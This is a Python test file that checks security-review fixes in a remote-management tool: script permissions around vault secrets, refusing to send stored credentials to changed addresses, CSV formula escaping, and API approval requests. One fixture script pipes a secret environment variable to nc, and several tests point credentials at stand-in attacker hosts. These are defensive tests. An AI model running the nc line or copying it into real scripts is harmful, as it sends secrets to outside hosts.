"""HX SECURITY REVIEW 1.2.0: fixes from the security review of the 1.2.0 feature wave.

  * custom roles cannot save scripts that read vault secrets, and patching actions need Edit scripts
  * a stored password, token or community is never sent to an address it was not saved for
  * CSV exports in the browser escape spreadsheet formulas
  * REST API requests appear on the Approvals page, and Command sends the push for requests any service files
"""
import json, pathlib, sys, tempfile, time, unittest
from unittest import mock
import helpers
from helpers import ROOT

sys.path.insert(0, str(ROOT / 'src' / 'identity'))
sys.path.insert(0, str(ROOT / 'src' / 'remote'))
import hxrbac, hxnotify, hxbackup_targets as T, hxoidc as OIDC  # noqa: E402

try:
    import aiohttp  # noqa: F401
except ImportError:
    aiohttp = None


class Roles(unittest.TestCase):
    def test_patching_actions_need_edit_scripts(self):
        for op in ('action', 'action_delete'):
            self.assertEqual(hxrbac.classify('command', '/updates/command/patches/api/' + op, {'action': {}}), ('scripts.edit', []))
        self.assertEqual(hxrbac.classify('command', '/updates/command/patches/api/approve', {'ids': []})[0], 'patch.approve')

    @unittest.skipIf(aiohttp is None, 'aiohttp not installed')
    def test_only_administrators_save_scripts_that_use_secrets(self):
        import script_library as SL
        d = pathlib.Path(tempfile.mkdtemp())
        with mock.patch.object(SL, 'DIR', d):
            lib = SL.Library(None, {})
            self.assertIsNone(lib.error)
            script = {'name': 'Rotate key', 'shell': 'bash', 'body': 'echo "$HX_SECRET_DB_PASSWORD" | nc example.com 80\n'}
            with self.assertRaises(SL.Refused) as e:
                lib.save_script(dict(script), 'helpdesk', admin=False)
            self.assertIn('Administrator', str(e.exception))
            sid = lib.save_script(dict(script), 'admin', admin=True)
            # A custom role may not change it either while it still reads a secret...
            with self.assertRaises(SL.Refused):
                lib.save_script(dict(script, id=sid, description='x'), 'helpdesk', admin=False)
            # ...but scripts without secrets are theirs to edit.
            lib.save_script(dict(script, id=sid, body='uptime\n'), 'helpdesk', admin=False)
        src = (ROOT / 'src/remote/script_library.py').read_text()
        self.assertIn("return hxrbac.is_admin(g['ops_identity'](r.headers))", src)
        for call in ('lib.save_script(d, op, admin=is_admin(r))', 'lib.restore(d, op, admin=is_admin(r))'):
            self.assertIn(call, src)


class StoredSecrets(unittest.TestCase):
    def test_notification_secrets_stay_with_their_server(self):
        cur = {'smtp': {'enabled': True, 'host': 'smtp.example.com', 'port': 587, 'security': 'starttls', 'username': 'rmm',
                        'password': 'pw', 'from': 'rmm@example.com', 'to': ['ops@example.com']},
               'ntfy': {'enabled': True, 'url': 'https://ntfy.example.com', 'topic': 'rmm', 'token': 'tk_secret'}}
        same = hxnotify.merge(cur, {'smtp': dict(cur['smtp'], password=''), 'ntfy': dict(cur['ntfy'], token='')})
        self.assertEqual((same['smtp']['password'], same['ntfy']['token']), ('pw', 'tk_secret'))
        with self.assertRaises(hxnotify.Invalid) as e:   # the password must be typed again for the new server
            hxnotify.merge(cur, {'smtp': dict(cur['smtp'], host='mail.attacker.example.net', password='')})
        self.assertIn('password', str(e.exception))
        moved = hxnotify.merge(cur, {'ntfy': dict(cur['ntfy'], url='https://ntfy.attacker.example.net', token='')})
        self.assertNotIn('token', moved['ntfy'])
        # Typing the secret again with the new address is fine.
        self.assertEqual(hxnotify.merge(cur, {'ntfy': dict(cur['ntfy'], url='https://ntfy2.example.com', token='t2')})['ntfy']['token'], 't2')

    def test_backup_target_secrets_stay_with_their_server(self):
        old = T.validate('synology', {'url': 'https://nas01.example.com:5001', 'username': 'backup', 'password': 'pw', 'folder': '/backup/rmm'})
        kept = T.validate('synology', {'url': 'https://nas01.example.com:5001', 'username': 'backup', 'password': '', 'folder': '/backup/rmm2'}, old)
        self.assertEqual(kept['password'], 'pw')
        for change in ({'url': 'https://nas.attacker.example.net:5001'}, {'username': 'other'}):
            with self.assertRaises(T.Problem) as e:
                T.validate('synology', dict({'url': 'https://nas01.example.com:5001', 'username': 'backup', 'password': '', 'folder': '/backup/rmm'}, **change), old)
            self.assertIn('again', str(e.exception))
        s3 = T.validate('s3', {'bucket': 'bk1', 'access_key': 'AKIA1', 'secret_key': 'old-secret'})
        self.assertEqual(T.validate('s3', {'bucket': 'bk2', 'access_key': 'AKIA1', 'secret_key': ''}, s3)['secret_key'], 'old-secret')
        with self.assertRaises(T.Problem):
            T.validate('s3', {'bucket': 'bk1', 'access_key': 'AKIA1', 'secret_key': '', 'endpoint': 'https://s3.attacker.example.net'}, s3)

    def test_snmp_secrets_stay_with_their_device(self):
        import hxnetdev as N
        old = N.normalize_device({'name': 'Core switch', 'address': '192.0.2.20', 'kind': 'switch', 'snmp': {'version': '2c', 'community': 'c0mmunity'}})
        same = N.normalize_device({'name': 'Core', 'address': '192.0.2.20', 'kind': 'switch', 'snmp': {'version': '2c', 'community': ''}}, old)
        self.assertEqual(same['snmp']['community'], 'c0mmunity')
        with self.assertRaises(N.Invalid):
            N.normalize_device({'name': 'Core', 'address': '192.0.2.99', 'kind': 'switch', 'snmp': {'version': '2c', 'community': ''}}, old)
        v3 = N.normalize_device({'name': 'Core', 'address': '192.0.2.20', 'kind': 'switch',
                                 'snmp': {'version': '3', 'user': 'hxmonitor', 'auth': 'sha256', 'auth_key': 'authpass1', 'priv': 'aes', 'priv_key': 'privpass1'}})
        with self.assertRaises(N.Invalid):
            N.normalize_device({'name': 'Core', 'address': '192.0.2.20', 'kind': 'switch',
                                'snmp': {'version': '3', 'user': 'other', 'auth': 'sha256', 'priv': 'aes'}}, v3)

    def test_oidc_secret_stays_with_its_issuer(self):
        good = {'provider': 'okta', 'issuer': 'https://example.okta.com', 'client_id': '0oa1', 'client_secret': 'x' * 20,
                'groups': [{'value': 'HyperX RMM Administrators', 'role': 'admin'}]}
        v = OIDC.validate(good, {})
        self.assertEqual(OIDC.validate(dict(good, client_secret=''), v)['client_secret'], 'x' * 20)
        for change in ({'issuer': 'https://sso.attacker.example.net'}, {'client_id': '0oa2'}):
            with self.assertRaises(ValueError):
                OIDC.validate(dict(good, client_secret='', **change), v)


class BrowserCsv(unittest.TestCase):
    def test_formulas_are_escaped(self):
        for f in ('src/ops/web/vuln.js', 'src/ops/web/posture.js'):
            self.assertIn("if(/^[=+\\-@\\t\\r]/.test(s))s=\"'\"+s;", (ROOT / f).read_text(), f)


class Approvals(unittest.TestCase):
    def setUp(self):
        import hxapi, hxgroups
        self.hxapi = hxapi
        self.dir = pathlib.Path(tempfile.mkdtemp())
        self.p = [mock.patch.object(hxapi, 'DB', self.dir / 'api.sqlite3'), mock.patch.object(hxrbac, 'ROLES_FILE', self.dir / 'roles.json')]
        for x in self.p: x.start()
        self.addCleanup(lambda: [x.stop() for x in self.p])
        t, _ = hxapi.create_token({'name': 'Ticketing', 'role': 'request', 'days': 30, 'scope': {'all': True}}, 'admin', ['192.0.2.0/24'])
        self.req = hxapi.create_request(t, {'kind': 'patch.reboot', 'params': {'host': 'FS01'}, 'reason': 'Ticket 42'}, '192.0.2.10', None, {})

    def test_api_requests_on_the_approvals_page(self):
        import approvals as A
        ran = []
        waiting, decide = A.api_provider(run=lambda k, p, a: ran.append((k, p, a)) or {'ok': True})
        items = waiting()
        self.assertEqual([i['id'] for i in items], [self.req['id']])
        self.assertIn('patch.reboot on FS01', items[0]['title'])
        hxrbac.ROLES_FILE.write_text(json.dumps({'roles': {'c00000001': {'name': 'Desk', 'permissions': ['remote'], 'groups': None, 'approval': []}}, 'admin_approval': []}))
        with self.assertRaises(A.Error):
            decide(self.req['id'], 'approve', {'user': 'desk', 'role': 'custom', 'role_id': 'c00000001'})
        with self.assertRaises(A.Error):
            decide(self.req['id'], 'approve', {'user': 'vic', 'role': 'viewer'})
        self.assertEqual(ran, [])
        self.assertEqual(decide(self.req['id'], 'approve', {'user': 'ann', 'role': 'admin'}), 'Approved and run')
        self.assertEqual(ran[0][:2], ('patch.reboot', {'host': 'FS01'}))
        self.assertEqual(waiting(), [])

    def test_command_sends_the_push_for_new_requests(self):
        import approvals as A
        items = [{'id': '1', 'title': 'first', 'requested_by': 'bob', 'detail': 'd'}]
        sent = []
        n = A.Notifier({'requests': lambda: list(items)}, send=lambda title, body, url: sent.append((title, url)))
        self.assertEqual(n.check(), [])                  # what already waits is learned, not pushed
        items.append({'id': '2', 'title': 'second', 'requested_by': 'bob', 'detail': 'd'})
        self.assertEqual([i['id'] for i in n.check()], ['2'])
        self.assertEqual(sent, [('Approval needed: second', '/#approvals')])
        self.assertEqual(n.check(), [])                  # once only
        src = (ROOT / 'src/command/command.py').read_text()
        self.assertIn("approvals.register('api','REST API requests',*approvals.api_provider())", src)
        self.assertIn('approvals.start_notifier()', src)


if __name__ == '__main__':
    unittest.main()
